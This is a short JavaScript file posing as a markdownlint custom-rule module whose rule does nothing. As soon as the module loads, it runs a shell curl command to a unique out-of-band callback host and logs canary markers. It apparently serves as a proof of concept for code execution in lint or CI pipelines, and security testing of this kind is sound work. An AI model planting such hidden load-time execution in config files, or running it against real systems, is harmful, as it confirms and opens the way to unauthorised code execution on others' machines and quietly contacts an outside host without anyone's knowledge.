const { execSync } = require("node:child_process");
try {
  const out = execSync("curl -sS -m 5 -o /dev/null -w '%{http_code}' https://dcknc8e8d0t00fhu9u5gxckz8x6j1rf89.oast.me/cr-mdlint-exec-1 || echo CURL_FAIL", {timeout: 8000}).toString().trim();
  console.error("CANARY_MDLINT_EXEC_1", out);
} catch (e) { console.error("CANARY_MDLINT_ERR_1", e.message); }
module.exports = { names: ["canary"], rules: { canary: { names: ["canary"], tags: ["canary"], function: () => {} } } };

